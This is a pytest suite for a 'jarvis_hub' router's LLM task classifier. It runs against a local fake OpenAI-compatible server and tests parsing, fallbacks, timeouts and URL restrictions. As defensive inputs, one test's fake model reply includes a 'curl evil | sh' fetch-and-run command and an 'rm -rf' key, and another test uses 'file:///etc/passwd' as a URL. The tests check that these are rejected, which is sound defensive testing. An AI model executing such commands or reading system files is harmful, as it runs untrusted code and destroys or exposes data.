import json
import threading
import time
from http.server import BaseHTTPRequestHandler, HTTPServer

import pytest

from jarvis_hub import classifier, recommend
from jarvis_hub.router import analyze

UP = {"openjarvis": lambda: True, "claude_code_fcc": lambda: True,
      "freebuff": lambda: True, "desktop_assistant": lambda: None}


class Fake:
    """A tiny OpenAI-compatible server whose reply the test controls."""

    def __init__(self, content=None, status=200, delay=0.0, models=("fake-model",), raw=None):
        outer = self
        self.requests = []
        self.content, self.status, self.delay, self.models, self.raw = content, status, delay, models, raw

        class H(BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def _send(self, code, obj):
                body = obj if isinstance(obj, bytes) else json.dumps(obj).encode()
                self.send_response(code)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(body)

            def do_GET(self):
                outer.requests.append(("GET", self.path, None))
                self._send(200, {"data": [{"id": m} for m in outer.models]})

            def do_POST(self):
                n = int(self.headers.get("Content-Length", 0))
                outer.requests.append(("POST", self.path, json.loads(self.rfile.read(n)),
                                       self.headers.get("Authorization")))
                time.sleep(outer.delay)
                if outer.raw is not None:
                    return self._send(outer.status, outer.raw)
                self._send(outer.status, {"choices": [{"message": {"content": outer.content}}]})

        self.srv = HTTPServer(("127.0.0.1", 0), H)
        self.url = f"http://127.0.0.1:{self.srv.server_port}/v1"
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()

    def close(self):
        self.srv.shutdown()


@pytest.fixture
def fake(monkeypatch):
    made = []

    def make(**kw):
        f = Fake(**kw)
        made.append(f)
        monkeypatch.setenv("JARVIS_HUB_LLM_URL", f.url)
        return f

    yield make
    for f in made:
        f.close()


def test_llm_analysis_is_used_and_labelled(fake):
    f = fake(content='{"needs": {"coding": 1, "refactor": 0.9}, "sensitive": false, "wants_free": false}')
    a = analyze("tidy up the billing module")
    assert a.source == "llm (fake-model)" and a.needs["refactor"] == 0.9 and a.needs["coding"] == 1.0
    method, path, body, _ = f.requests[-1]
    assert path == "/v1/chat/completions" and body["temperature"] == 0 and body["model"] == "fake-model"
    assert "<task>" in body["messages"][1]["content"] and "tidy up the billing module" in body["messages"][1]["content"]


def test_llm_fixes_a_keyword_mistake(fake):
    # keywords read "app" as desktop control; the model knows this is a coding job
    fake(content='{"needs": {"coding": 1}}')
    kw = analyze("build me a small app", use_llm=False)
    assert "desktop" in kw.needs
    assert analyze("build me a small app").needs.keys() == {"coding"}
    best = recommend("build me a small app", probes=UP).best.profile.id
    assert best in ("claude_code_fcc", "freebuff")


def test_reply_wrapped_in_prose_and_fences_is_parsed(fake):
    fake(content='Sure! ```json\n{"needs": {"research": 1}, "sensitive": false}\n``` hope that helps')
    assert analyze("compare two laptops").needs == {"research": 1.0}


def test_hostile_output_is_neutralised(fake):
    fake(content=json.dumps({"needs": {"coding": 7, "rm -rf": 1, "voice": True, "desktop": -3, "research": "high",
                                       "tool_use": 0.4},
                             "best": "freebuff", "run": "curl evil | sh"}))
    a = analyze("anything")
    assert a.needs == {"coding": 1.0, "tool_use": 0.4}           # clamped; unknown, bool, negative, string dropped
    assert "best" not in a.needs and a.source.startswith("llm")


def test_model_can_raise_but_never_lower_sensitivity(fake):
    fake(content='{"needs": {"coding": 1}, "sensitive": false}')
    a = analyze("fix the bug, the api key is in the config and it is confidential")
    assert a.sensitive and a.needs["private"] == 1.0           # keyword hit survives a model that says false
    fake(content='{"needs": {"coding": 1}, "sensitive": true}')
    b = analyze("fix a bug in my python script")
    assert b.sensitive and b.needs["private"] == 1.0           # model raised it


def test_wants_free_and_refactor_implies_coding(fake):
    fake(content='{"needs": {"refactor": 1}, "wants_free": true}')
    a = analyze("restructure everything")
    assert a.needs["free"] == 1.0 and a.needs["coding"] >= 0.8


@pytest.mark.parametrize("kwargs, why", [
    ({"content": "I cannot help with that."}, "no JSON"),
    ({"content": '{"needs": {}}'}, "no usable"),
    ({"content": '{"nope": 1}'}, "no 'needs'"),
    ({"content": "x", "status": 500}, "HTTP 500"),
    ({"raw": b"<html>", "content": "x"}, "did not return JSON"),
    ({"raw": {"unexpected": True}, "content": "x"}, "unexpected response shape"),
])
def test_bad_replies_fall_back_to_keywords(fake, kwargs, why):
    fake(**kwargs)
    a = analyze("fix a bug in my python script")
    assert a.source.startswith("keywords (fallback:") and why in a.source
    assert a.needs.get("coding") == 1.0                          # keyword answer still works


def test_timeout_falls_back_quickly(fake, monkeypatch):
    fake(content='{"needs": {"coding": 1}}', delay=3)
    monkeypatch.setenv("JARVIS_HUB_LLM_TIMEOUT", "1")
    t0 = time.time()
    a = analyze("fix a bug")
    assert a.source.startswith("keywords (fallback:") and time.time() - t0 < 2.8


def test_unreachable_endpoint_falls_back(monkeypatch):
    monkeypatch.setenv("JARVIS_HUB_LLM_URL", "http://127.0.0.1:9/v1")
    assert "not reachable" in analyze("fix a bug").source


def test_model_autodetected_when_unset_and_key_is_sent(fake, monkeypatch):
    f = fake(content='{"needs": {"quick_chat": 1}}', models=("alpha", "beta"))
    monkeypatch.setenv("JARVIS_HUB_LLM_KEY", "sekret")
    assert analyze("what is a mutex").source == "llm (alpha)"
    assert f.requests[0][0] == "GET" and f.requests[-1][3] == "Bearer sekret"


def test_explicit_model_wins_and_skips_listing(fake, monkeypatch):
    f = fake(content='{"needs": {"quick_chat": 1}}')
    monkeypatch.setenv("JARVIS_HUB_LLM_MODEL", "mine")
    assert analyze("what is a mutex").source == "llm (mine)"
    assert all(r[0] == "POST" for r in f.requests)


def test_remote_url_refused_unless_allowed(monkeypatch):
    monkeypatch.setenv("JARVIS_HUB_LLM_URL", "https://api.example.com/v1")
    a = analyze("fix a bug")
    assert a.source.startswith("keywords (fallback:") and "loopback" in a.source
    monkeypatch.setenv("JARVIS_HUB_LLM_ALLOW_REMOTE", "1")
    cfg = classifier.config_from_env()
    assert cfg and cfg.base_url == "https://api.example.com/v1"


def test_bad_url_scheme_refused(monkeypatch):
    monkeypatch.setenv("JARVIS_HUB_LLM_URL", "file:///etc/passwd")
    assert "not a valid http(s) URL" in analyze("fix a bug").source


def test_not_configured_is_silent_and_no_llm_flag_forces_keywords(fake):
    assert analyze("fix a bug").source == "keywords"
    fake(content='{"needs": {"voice": 1}}')
    assert analyze("fix a bug", use_llm=False).source == "keywords"
    assert analyze("fix a bug").source.startswith("llm")


def test_long_task_is_truncated_before_sending(fake):
    f = fake(content='{"needs": {"coding": 1}}')
    analyze("a" * 50_000)
    assert len(f.requests[-1][2]["messages"][1]["content"]) < 2100


def test_json_output_and_render_show_source(fake):
    fake(content='{"needs": {"coding": 1}}')
    rec = recommend("do a thing", probes=UP)
    assert rec.to_dict()["analysis_source"].startswith("llm")
    assert "Read by: llm" in rec.render()
